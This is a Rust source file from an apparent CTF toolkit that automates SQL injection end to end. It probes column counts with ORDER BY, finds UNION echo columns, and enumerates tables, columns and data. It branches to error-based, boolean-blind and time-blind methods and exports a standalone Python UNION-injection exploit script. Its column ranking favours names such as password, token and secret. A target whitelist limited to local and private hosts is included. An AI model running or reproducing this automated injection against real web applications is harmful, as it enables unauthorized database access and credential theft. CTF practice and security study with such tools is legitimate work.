//! SQLi 一把梭状态机（beta1 核心闭环）。
//!
//! 链路：投递 URL/参数 → orderby_probe 探列数 → union_probe 找回显列
//!      → union_extract tables → union_extract columns(逐表) → union_extract data → flag 正则
//! 一旦某步失败或没有回显，停下并给出 2–3 个可选方案（DecisionPoint），用户选定后继续。
//! 任意工具输出命中 flag 立即写回黑板 `flag`/`flags`，并停止后续步骤。

use crate::flags::extract_flags;
use crate::policy::TargetDecision;
use crate::runner::{RunRecord, Runner, RunnerError};
use crate::workspace::Workspace;
use regex::Regex;
use serde::{Deserialize, Serialize};
use serde_json::{Map, Value};
use std::collections::BTreeMap;
use std::path::PathBuf;
use url::Url;

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct BranchAction {
    /// 选定分支后要执行的工具 id（None 表示仅提示/手动操作）
    pub tool: Option<String>,
    /// 传给工具的参数覆盖（会做 JSON → CLI 转换）
    pub overrides: BTreeMap<String, Value>,
    /// 给用户看的说明
    #[serde(default)]
    pub note: Option<String>,
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct BranchOption {
    pub id: String,
    pub label: String,
    pub detail: String,
    pub action: BranchAction,
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct DecisionPoint {
    pub id: String,
    pub step: String,
    pub title: String,
    pub reason: String,
    pub options: Vec<BranchOption>,
}

#[derive(Serialize, Deserialize, Clone, Debug)]
#[serde(tag = "status", rename_all = "snake_case")]
pub enum SqliOutcome {
    FlagFound {
        flag: String,
        message: String,
    },
    NeedsDecision {
        decision: DecisionPoint,
        message: String,
    },
    NeedsAuth {
        auth: TargetDecision,
        message: String,
    },
    Failed {
        message: String,
    },
    Done {
        message: String,
    },
}

pub struct Session {
    pub ws: Workspace,
    pub runner: Runner,
    /// 当前待选分支（option id → option），与 ws.decision 同步
    pub pending: BTreeMap<String, BranchOption>,
    pub exp_path: Option<PathBuf>,
}

impl Session {
    pub fn new(ws: Workspace, runner: Runner) -> Self {
        Self {
            ws,
            runner,
            pending: BTreeMap::new(),
            exp_path: None,
        }
    }

    /// 用户确认授权：把 host 加入当前工作区白名单（scan=true 时同时授权扫描/注入类操作）。
    pub fn authorize_target(&mut self, url: &str, scan: bool) -> Option<crate::policy::WhitelistEntry> {
        let e = self.ws.policy.authorize(url, scan);
        let _ = self.ws.save_state();
        e
    }

    pub fn check_target(&self, url: &str, scan: bool) -> TargetDecision {
        self.ws.policy.check(url, scan)
    }

    // ------------------------------------------------------------------
    // SQLi 一把梭
    // ------------------------------------------------------------------

    pub fn oneclick_sqli(
        &mut self,
        url: &str,
        param: Option<&str>,
        quote: Option<&str>,
        comment: Option<&str>,
    ) -> SqliOutcome {
        let url = url.trim();
        if url.is_empty() {
            return SqliOutcome::Failed {
                message: "请先填写目标 URL（例如 http://127.0.0.1:8899/vuln/get?id=1）".into(),
            };
        }
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(e) => {
                return SqliOutcome::Failed {
                    message: format!("URL 解析失败：{e}"),
                }
            }
        };
        let qs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        let param_val = param
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .or_else(|| qs.first().map(|(k, _)| k.clone()));
        let Some(param_val) = param_val else {
            return SqliOutcome::Failed {
                message: "URL 里没有查询参数，请用参数输入框指定注入参数名（如 id）".into(),
            };
        };
        let base = qs
            .iter()
            .find(|(k, _)| k == &param_val)
            .map(|(_, v)| v.clone())
            .filter(|v| !v.is_empty())
            .unwrap_or_else(|| "1".into());
        let quote_val = quote.filter(|s| !s.is_empty()).unwrap_or("'").to_string();
        let comment_val = comment
            .filter(|s| !s.is_empty())
            .unwrap_or("-- -")
            .to_string();

        // 播种基础事实
        self.ws.facts.set("target.url", url, "user");
        self.ws.facts.set("target.param", &param_val, "user");
        self.ws.facts.set("target.base", &base, "user");
        self.ws.facts.set("target.quote", &quote_val, "user");
        self.ws.facts.set("target.comment", &comment_val, "user");
        self.ws.decision = None;
        self.pending.clear();
        let _ = self.ws.save_state();

        // 授权白名单检查（扫描/注入类默认限本机/私网；首次需确认）
        let decision = self.ws.policy.check(url, true);
        if !decision.is_allowed() {
            return SqliOutcome::NeedsAuth {
                auth: decision,
                message: "目标尚未授权：确认后会把该 host 加入当前工作区白名单（仅本工作区有效）".into(),
            };
        }

        // 第 1 步：orderby_probe（quote/comment 由 target.* 事实绑定）
        match self.run_step("orderby_probe", Map::new()) {
            Ok(rec) => {
                if rec.status != "ok" || self.ws.facts.get("sqli.columns").is_none() {
                    return self.decision_orderby_failed(&rec);
                }
            }
            Err(out) => return out,
        }

        // 第 2 步：union_probe --cols
        self.stage_union_probe()
    }

    fn stage_union_probe(&mut self) -> SqliOutcome {
        let cols = self.ws.facts.get("sqli.columns").unwrap_or("").to_string();
        if cols.is_empty() {
            return self.decision_orderby_failed_msg("缺少 sqli.columns 事实，无法继续 UNION 探测");
        }
        let mut ov = Map::new();
        ov.insert("cols".into(), Value::String(cols));
        match self.run_step("union_probe", ov) {
            Ok(rec) => {
                if rec.status != "ok" || self.ws.facts.get("sqli.echo_col").is_none() {
                    return self.decision_union_failed(&rec);
                }
            }
            Err(out) => return out,
        }
        self.stage_extract()
    }

    fn stage_extract(&mut self) -> SqliOutcome {
        let cols = self.ws.facts.get("sqli.columns").unwrap_or("3").to_string();
        let pos = self.ws.facts.get("sqli.echo_col").unwrap_or("1").to_string();

        // 3) 枚举表
        let mut ov = Map::new();
        ov.insert("cols".into(), Value::String(cols.clone()));
        ov.insert("pos".into(), Value::String(pos.clone()));
        ov.insert("what".into(), Value::String("tables".into()));
        match self.run_step("union_extract", ov) {
            Ok(rec) => {
                if rec.status != "ok" || self.ws.facts.get("sqli.tables").is_none() {
                    return self.decision_tables_failed(&rec);
                }
            }
            Err(out) => return out,
        }

        // 4) 逐表枚举列，再抽候选字段
        let tables_raw = self.ws.facts.get("sqli.tables").unwrap_or("").to_string();
        let tables: Vec<String> = tables_raw
            .split(',')
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty() && !s.starts_with("sqlite_"))
            .take(8)
            .collect();
        if tables.is_empty() {
            return self.decision_tables_failed_msg("sqli.tables 为空：没有可枚举的表");
        }

        let col_pref = Regex::new(r"(?i)(flag|secret|value|password|passwd|key|token|content)").unwrap();
        for table in &tables {
            let mut ov = Map::new();
            ov.insert("cols".into(), Value::String(cols.clone()));
            ov.insert("pos".into(), Value::String(pos.clone()));
            ov.insert("what".into(), Value::String("columns".into()));
            ov.insert("table".into(), Value::String(table.clone()));
            let col_rec = match self.run_step("union_extract", ov) {
                Ok(r) => r,
                Err(out) => return out,
            };
            let cols_text = col_rec
                .json
                .as_ref()
                .and_then(|j| j.get("value"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            if cols_text.trim().is_empty() {
                continue;
            }
            self.ws
                .facts
                .set(&format!("sqli.columns.{table}"), &cols_text, "union_extract");
            let mut columns: Vec<String> = cols_text
                .split(',')
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .collect();
            // 候选列排序：flag 优先，其次名字像敏感字段的，最后兜底第一列
            columns.sort_by_key(|c| {
                let lc = c.to_ascii_lowercase();
                if lc == "flag" {
                    0
                } else if lc.contains("flag") {
                    1
                } else if col_pref.is_match(c) {
                    2
                } else {
                    3
                }
            });
            for column in columns.iter().take(2) {
                let mut ov = Map::new();
                ov.insert("cols".into(), Value::String(cols.clone()));
                ov.insert("pos".into(), Value::String(pos.clone()));
                ov.insert("what".into(), Value::String("data".into()));
                ov.insert("table".into(), Value::String(table.clone()));
                ov.insert("column".into(), Value::String(column.clone()));
                let data_rec = match self.run_step("union_extract", ov) {
                    Ok(r) => r,
                    Err(out) => return out,
                };
                if let Some(flag) = data_rec.flag.clone() {
                    self.ws
                        .facts
                        .set("sqli.flag_table", table.clone(), "solver");
                    self.ws
                        .facts
                        .set("sqli.flag_column", column.clone(), "solver");
                    self.ws.decision = None;
                    self.pending.clear();
                    let _ = self.ws.save_state();
                    return SqliOutcome::FlagFound {
                        flag: flag.clone(),
                        message: format!("已从 {table}.{column} 取到 flag，可通过右侧导出 exp.py / writeup.md / 做题包 zip"),
                    };
                }
            }
        }
        self.decision_no_flag()
    }

    // ------------------------------------------------------------------
    // 分支决策
    // ------------------------------------------------------------------

    fn build_decision(
        &mut self,
        id: &str,
        step: &str,
        title: &str,
        reason: &str,
        options: Vec<BranchOption>,
    ) -> SqliOutcome {
        if options.len() < 2 {
            return SqliOutcome::Failed {
                message: format!("{title}：{reason}"),
            };
        }
        let dp = DecisionPoint {
            id: id.to_string(),
            step: step.to_string(),
            title: title.to_string(),
            reason: reason.to_string(),
            options,
        };
        self.pending.clear();
        for o in &dp.options {
            self.pending.insert(o.id.clone(), o.clone());
        }
        self.ws.decision = Some(dp.clone());
        let _ = self.ws.save_state();
        SqliOutcome::NeedsDecision {
            decision: dp,
            message: "自动链路已暂停：请在 2–3 个方案中选择一个继续".into(),
        }
    }

    fn decision_orderby_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "orderby_probe 未得到列数（状态 {}，退出码 {:?}）：{}",
            rec.status,
            rec.exit_code,
            rec.stderr.lines().next().unwrap_or("").chars().take(160).collect::<String>()
        );
        self.decision_orderby_failed_msg(&reason)
    }

    fn decision_orderby_failed_msg(&mut self, reason: &str) -> SqliOutcome {
        let options = vec![
            BranchOption {
                id: "retry-orderby-numeric".into(),
                label: "数字型重试（quote 置空）".into(),
                detail: "可能是数字型注入点，清空闭合引号再跑一次 orderby_probe".into(),
                action: BranchAction {
                    tool: Some("orderby_probe".into()),
                    overrides: BTreeMap::from([("quote".to_string(), Value::String("".into()))]),
                    note: Some("数字型：--quote \"\"".into()),
                },
            },
            BranchOption {
                id: "union-scan".into(),
                label: "UNION 自动扫列".into(),
                detail: "跳过 orderby，用 union_probe --union-scan 从 1 列试到 20 列".into(),
                action: BranchAction {
                    tool: Some("union_probe".into()),
                    overrides: BTreeMap::from([
                        ("union-scan".to_string(), Value::String("true".into())),
                        ("max".to_string(), Value::String("20".into())),
                    ]),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "改用布尔盲注判据".into(),
                detail: "无回显时用 bool_compare 找 OK/FAIL 两种响应作为真假判据".into(),
                action: BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
        ];
        self.build_decision("orderby_failed", "orderby_probe", "列数探测失败", reason, options)
    }

    fn decision_union_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let visible_empty = rec
            .json
            .as_ref()
            .and_then(|j| j.get("visible"))
            .and_then(|v| v.as_array())
            .map(|a| a.is_empty())
            .unwrap_or(false);
        let reason = if visible_empty {
            "UNION 写入成功但没有回显列：可能页面不回显（盲注）或被过滤".to_string()
        } else {
            format!(
                "union_probe 失败（状态 {}，退出码 {:?}）：{}",
                rec.status,
                rec.exit_code,
                rec.stderr.lines().next().unwrap_or("").chars().take(160).collect::<String>()
            )
        };
        let options = vec![
            BranchOption {
                id: "err-payload".into(),
                label: "报错注入探测".into(),
                detail: "用 err_payload 试 extractvalue/updatexml 等报错回显".into(),
                action: BranchAction {
                    tool: Some("err_payload".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "布尔盲注判据".into(),
                detail: "用 bool_compare 判断 true/false 两种页面响应".into(),
                action: BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "time-calibrate".into(),
                label: "时间盲注校准".into(),
                detail: "用 time_calibrate 校准 sleep 延迟阈值（完全无回显时）".into(),
                action: BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
        ];
        self.build_decision("union_probe_failed", "union_probe", "UNION 回显探测失败", &reason, options)
    }

    fn decision_tables_failed(&mut self, rec: &RunRecord) -> SqliOutcome {
        let reason = format!(
            "union_extract tables 失败（状态 {}，退出码 {:?}）：{}",
            rec.status,
            rec.exit_code,
            rec.stderr.lines().next().unwrap_or("").chars().take(160).collect::<String>()
        );
        self.decision_tables_failed_msg(&reason)
    }

    fn decision_tables_failed_msg(&mut self, reason: &str) -> SqliOutcome {
        let options = vec![
            BranchOption {
                id: "err-payload".into(),
                label: "报错注入探测".into(),
                detail: "用 err_payload 试 extractvalue/updatexml 等报错回显".into(),
                action: BranchAction {
                    tool: Some("err_payload".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-compare".into(),
                label: "布尔盲注判据".into(),
                detail: "用 bool_compare 找页面真假状态，再决定是否跑 bool_engine".into(),
                action: BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
            BranchOption {
                id: "time-calibrate".into(),
                label: "时间盲注校准".into(),
                detail: "完全无回显时用 time_calibrate 校准延迟基线".into(),
                action: BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            },
        ];
        self.build_decision("tables_failed", "union_extract", "库表枚举失败", reason, options)
    }

    fn decision_no_flag(&mut self) -> SqliOutcome {
        let options = vec![
            BranchOption {
                id: "err-extract-flag".into(),
                label: "报错注入取 flag".into(),
                detail: "err_extract --what flag：如果目标有回显的 SQL 报错可换一条路".into(),
                action: BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            },
            BranchOption {
                id: "bool-engine-flag".into(),
                label: "布尔盲注取 flag".into(),
                detail: "bool_engine 用子查询问 flag（需要先确认 OK/FAIL 判据）".into(),
                action: BranchAction {
                    tool: Some("bool_engine".into()),
                    overrides: BTreeMap::from([
                        (
                            "sql".to_string(),
                            Value::String("(SELECT flag FROM users LIMIT 1)".into()),
                        ),
                        ("true".to_string(), Value::String("OK".into())),
                        ("false".to_string(), Value::String("FAIL".into())),
                    ]),
                    note: Some("表/列名可按实际情况修改".into()),
                },
            },
            BranchOption {
                id: "flag-hunt".into(),
                label: "flag_hunt 全量扫".into(),
                detail: "用 v1 的 flag_hunt 脚本把常见表/列再扫一遍".into(),
                action: BranchAction {
                    tool: Some("flag_hunt".into()),
                    overrides: BTreeMap::from([("max-cols".to_string(), Value::String("20".into()))]),
                    note: None,
                },
            },
        ];
        self.build_decision(
            "no_flag",
            "union_extract",
            "一把梭未直接拿到 flag",
            "已枚举库表并尝试候选列，但输出里没有匹配到 flag 正则；可选其他注入路线继续",
            options,
        )
    }

    fn decision_branch_failed(&mut self, from_label: &str, rec: &RunRecord, tried: &[&str]) -> SqliOutcome {
        let reason = format!(
            "{} 未产出 flag（状态 {}，退出码 {:?}）",
            from_label, rec.status, rec.exit_code
        );
        let candidates: Vec<(&str, &str, &str, BranchAction)> = vec![
            (
                "err-extract-flag",
                "报错注入取 flag",
                "err_extract --what flag",
                BranchAction {
                    tool: Some("err_extract".into()),
                    overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                    note: None,
                },
            ),
            (
                "bool-compare",
                "布尔盲注判据",
                "bool_compare 找真假响应",
                BranchAction {
                    tool: Some("bool_compare".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            ),
            (
                "time-calibrate",
                "时间盲注校准",
                "time_calibrate 校准延迟",
                BranchAction {
                    tool: Some("time_calibrate".into()),
                    overrides: BTreeMap::new(),
                    note: None,
                },
            ),
        ];
        let options: Vec<BranchOption> = candidates
            .into_iter()
            .filter(|(id, _, _, _)| !tried.contains(id))
            .map(|(id, label, detail, action)| BranchOption {
                id: id.to_string(),
                label: label.to_string(),
                detail: detail.to_string(),
                action,
            })
            .collect();
        if options.is_empty() {
            return SqliOutcome::Done {
                message: format!("{reason}；所有预设分支均已尝试，可手动在右侧运行脚本或调整参数"),
            };
        }
        self.build_decision("branch_failed", "branch", "分支执行未命中", &reason, options)
    }

    /// 用户在分支卡片上选定一个方案：执行其工具，并按结果继续下一步。
    pub fn choose_branch(&mut self, option_id: &str) -> SqliOutcome {
        let Some(dp) = self.ws.decision.clone() else {
            return SqliOutcome::Failed {
                message: "当前没有待选择的决策点".into(),
            };
        };
        let Some(opt) = dp.options.iter().find(|o| o.id == option_id).cloned() else {
            return SqliOutcome::Failed {
                message: format!("未知方案：{option_id}"),
            };
        };
        self.ws.decision = None;
        self.pending.clear();
        let Some(tool) = opt.action.tool.clone() else {
            let _ = self.ws.save_state();
            return SqliOutcome::Done {
                message: opt
                    .action
                    .note
                    .clone()
                    .unwrap_or_else(|| "已记录选择（无自动动作）".into()),
            };
        };
        let mut ov = Map::new();
        for (k, v) in &opt.action.overrides {
            ov.insert(k.clone(), v.clone());
        }
        let rec = match self.run_step(&tool, ov) {
            Ok(r) => r,
            Err(out) => return out,
        };
        if let Some(flag) = rec.flag.clone() {
            let _ = self.ws.save_state();
            return SqliOutcome::FlagFound {
                flag: flag.clone(),
                message: format!("方案「{}」命中 flag", opt.label),
            };
        }
        // 某些分支执行完可能会补全事实 → 继续后续阶段
        match tool.as_str() {
            "orderby_probe" => {
                if rec.status == "ok" && self.ws.facts.get("sqli.columns").is_some() {
                    let _ = self.ws.save_state();
                    return self.stage_union_probe();
                }
                return self.decision_orderby_failed(&rec);
            }
            "union_probe" => {
                if rec.status == "ok" && self.ws.facts.get("sqli.echo_col").is_some() {
                    let _ = self.ws.save_state();
                    return self.stage_extract();
                }
                return self.decision_union_failed(&rec);
            }
            "err_payload" => {
                let options = vec![
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "err_payload 探测完成后，用 err_extract --what flag 直接取 flag".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "bool-compare".into(),
                        label: "布尔盲注判据".into(),
                        detail: "没有报错回显时改走布尔盲注".into(),
                        action: BranchAction {
                            tool: Some("bool_compare".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "time-calibrate".into(),
                        label: "时间盲注校准".into(),
                        detail: "完全无回显时改走时间盲注".into(),
                        action: BranchAction {
                            tool: Some("time_calibrate".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                ];
                return self.build_decision(
                    "after_err_payload",
                    "branch",
                    "报错注入探测完成",
                    "err_payload 未直接产出 flag，选择下一步路线",
                    options,
                );
            }
            "bool_compare" => {
                let options = vec![
                    BranchOption {
                        id: "bool-engine-flag".into(),
                        label: "布尔盲注取 flag".into(),
                        detail: "用 bool_engine 逐位问 flag".into(),
                        action: BranchAction {
                            tool: Some("bool_engine".into()),
                            overrides: BTreeMap::from([
                                (
                                    "sql".to_string(),
                                    Value::String("(SELECT flag FROM users LIMIT 1)".into()),
                                ),
                                ("true".to_string(), Value::String("OK".into())),
                                ("false".to_string(), Value::String("FAIL".into())),
                            ]),
                            note: Some("表/列名可按实际修改".into()),
                        },
                    },
                    BranchOption {
                        id: "time-calibrate".into(),
                        label: "时间盲注校准".into(),
                        detail: "布尔判据不明显时改时间盲注".into(),
                        action: BranchAction {
                            tool: Some("time_calibrate".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "同时尝试报错回显路线".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                ];
                return self.build_decision(
                    "after_bool_compare",
                    "branch",
                    "布尔判据探测完成",
                    "bool_compare 已执行，选择下一步路线",
                    options,
                );
            }
            "time-calibrate" => {
                let options = vec![
                    BranchOption {
                        id: "time-engine-flag".into(),
                        label: "时间盲注取 flag".into(),
                        detail: "用 time_engine --what flag 逐位取 flag".into(),
                        action: BranchAction {
                            tool: Some("time_engine".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "bool-compare".into(),
                        label: "布尔盲注判据".into(),
                        detail: "改走布尔盲注".into(),
                        action: BranchAction {
                            tool: Some("bool_compare".into()),
                            overrides: BTreeMap::new(),
                            note: None,
                        },
                    },
                    BranchOption {
                        id: "err-extract-flag".into(),
                        label: "报错注入取 flag".into(),
                        detail: "尝试报错回显路线".into(),
                        action: BranchAction {
                            tool: Some("err_extract".into()),
                            overrides: BTreeMap::from([("what".to_string(), Value::String("flag".into()))]),
                            note: None,
                        },
                    },
                ];
                return self.build_decision(
                    "after_time_calibrate",
                    "branch",
                    "时间盲注校准完成",
                    "time_calibrate 已执行，选择下一步路线",
                    options,
                );
            }
            _ => {}
        }
        let tried = vec![option_id];
        self.decision_branch_failed(&opt.label, &rec, &tried)
    }

    // ------------------------------------------------------------------
    // 单步执行封装（统一把策略拦截/错误转成 SqliOutcome）
    // ------------------------------------------------------------------

    fn run_step(&mut self, tool_id: &str, overrides: Map<String, Value>) -> Result<RunRecord, SqliOutcome> {
        match self.runner.run_tool(&mut self.ws, tool_id, &overrides) {
            Ok(r) => {
                if let Some(flag) = &r.flag {
                    // flag 已在 Runner 内写入黑板；solver 直接收束
                    let _ = flag;
                }
                Ok(r)
            }
            Err(RunnerError::PolicyBlocked(d)) => Err(SqliOutcome::NeedsAuth {
                auth: d,
                message: "该操作超出当前白名单授权范围，请先确认后再继续".into(),
            }),
            Err(e) => Err(SqliOutcome::Failed {
                message: format!("执行 {tool_id} 出错：{e}"),
            }),
        }
    }

    // ------------------------------------------------------------------
    // 导出 exp.py / writeup / zip
    // ------------------------------------------------------------------

    /// 根据本次一把梭实际成功的提取记录，生成可直接运行的独立 exp.py（写入 scripts/exp.py）。
    pub fn export_sqli_exp(&mut self) -> Result<PathBuf, String> {
        let facts = &self.ws.facts;
        let url = facts.get("target.url").unwrap_or("").to_string();
        if url.is_empty() {
            return Err("当前黑板上没有 target.url，无法导出 exp.py".into());
        }
        let param = facts.get("target.param").unwrap_or("id").to_string();
        let base = facts.get("target.base").unwrap_or("1").to_string();
        let quote = facts.get("target.quote").unwrap_or("'").to_string();
        let comment = facts.get("target.comment").unwrap_or("-- -").to_string();
        let cols = facts.get("sqli.columns").unwrap_or("3").to_string();
        let pos = facts.get("sqli.echo_col").unwrap_or("1").to_string();

        // 优先采用实际成功过的 union_extract data 记录里的 table/column
        let mut out_table = facts.get("sqli.flag_table").unwrap_or("").to_string();
        let mut out_column = facts.get("sqli.flag_column").unwrap_or("").to_string();
        for a in self.ws.actions.iter().rev() {
            if a.tool == "union_extract"
                && a.status == "ok"
                && a.resolved_args.get("what").map(|s| s == "data").unwrap_or(false)
                && a.flag.is_some()
            {
                if let Some(t) = a.resolved_args.get("table") {
                    out_table = t.clone();
                }
                if let Some(c) = a.resolved_args.get("column") {
                    out_column = c.clone();
                }
                break;
            }
        }
        if out_table.is_empty() || out_column.is_empty() {
            out_table = "users".into();
            out_column = "flag".into();
        }

        let code = format!(
            r#"#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CTFkit 2.0 beta1 导出的 SQLi 复现脚本（可自由修改后运行）。
默认复现 UNION 注入提取 {table}.{column} 的请求；也可以用命令行覆盖：
    python exp.py
    python exp.py --table secrets --column value
"""
import argparse
import re
import urllib.parse
import urllib.request

URL = {url:?}
PARAM = {param:?}
BASE = {base:?}
QUOTE = {quote:?}
COMMENT = {comment:?}
COLS = {cols}
POS = {pos}
TABLE = {table:?}
COLUMN = {column:?}
FLAG_RE = re.compile(r"(?i)(?:flag|ctf|key|nss|isctf|dasctf|ctfhub){{[^}}\r\n]{{1,200}}}}")


def build_inject_url(table=TABLE, column=COLUMN, sql=None):
    """复刻 CTFkit web/sqli_common.build_inject_url 的拼装方式。"""
    if sql:
        expr = sql if sql.strip().startswith("(") else "(" + sql.strip() + ")"
    else:
        expr = "(SELECT %s FROM %s LIMIT 1)" % (column, table)
    fillers = ["NULL"] * COLS
    fillers[POS - 1] = expr
    payload = " UNION SELECT " + ",".join(fillers)
    u = urllib.parse.urlparse(URL)
    qs = urllib.parse.parse_qs(u.query, keep_blank_values=True)
    qs[PARAM] = [BASE + QUOTE + " AND 1=2 " + payload + COMMENT]
    return u._replace(query=urllib.parse.urlencode(qs, doseq=True)).geturl()


def main():
    ap = argparse.ArgumentParser(description="CTFkit SQLi 复现脚本")
    ap.add_argument("--table", default=TABLE)
    ap.add_argument("--column", default=COLUMN)
    ap.add_argument("--sql", help="自定义子查询，例如 \"(SELECT value FROM secrets LIMIT 1)\"")
    a = ap.parse_args()
    target = build_inject_url(a.table, a.column, a.sql)
    print("[*] 请求:", target)
    req = urllib.request.Request(target, headers={{"User-Agent": "CTFkit-exp/2.0"}})
    with urllib.request.urlopen(req, timeout=10) as r:
        body = r.read().decode("utf-8", "ignore")
    flags = []
    for m in FLAG_RE.finditer(body):
        if m.group(0) not in flags:
            flags.append(m.group(0))
    if flags:
        for f in flags:
            print("[+] FLAG:", f)
    else:
        print("[-] 响应中未匹配到 flag，长度", len(body))
        print(body[:800])


if __name__ == "__main__":
    main()
"#,
            table = out_table,
            column = out_column,
            url = url,
            param = param,
            base = base,
            quote = quote,
            comment = comment,
            cols = cols.parse::<u32>().unwrap_or(3),
            pos = pos.parse::<u32>().unwrap_or(1),
        );

        let path = self.ws.root.join("scripts").join("exp.py");
        if let Some(p) = path.parent() {
            std::fs::create_dir_all(p).map_err(|e| e.to_string())?;
        }
        std::fs::write(&path, &code).map_err(|e| e.to_string())?;
        self.ws.register_artifact("scripts/exp.py", "export");
        self.ws.facts.set("export.exp", "scripts/exp.py", "export");
        self.ws.save_state()?;
        self.exp_path = Some(path.clone());
        Ok(path)
    }

    /// 读取工作区中任意文本文件（相对路径，防目录穿越）。
    pub fn read_workspace_file(&self, rel: &str) -> Result<String, String> {
        let p = self.safe_join(rel)?;
        std::fs::read_to_string(&p).map_err(|e| format!("读取 {rel} 失败: {e}"))
    }

    /// 写工作区文本文件（内置编辑器保存用，防目录穿越）。
    pub fn write_workspace_file(&mut self, rel: &str, content: &str) -> Result<PathBuf, String> {
        let p = self.safe_join(rel)?;
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        std::fs::write(&p, content).map_err(|e| e.to_string())?;
        self.ws.register_artifact(rel, "editor");
        self.ws.save_state()?;
        Ok(p)
    }

    pub fn safe_join(&self, rel: &str) -> Result<PathBuf, String> {
        let rel = rel.replace('\\', "/");
        if rel.contains("..") || rel.starts_with('/') || rel.contains(':') {
            return Err(format!("非法路径: {rel}"));
        }
        Ok(self.ws.root.join(rel))
    }

    /// 校验一条文本里是否含 flag（给前端/测试用）。
    pub fn scan_flags(&self, text: &str) -> Vec<String> {
        extract_flags(text)
    }
}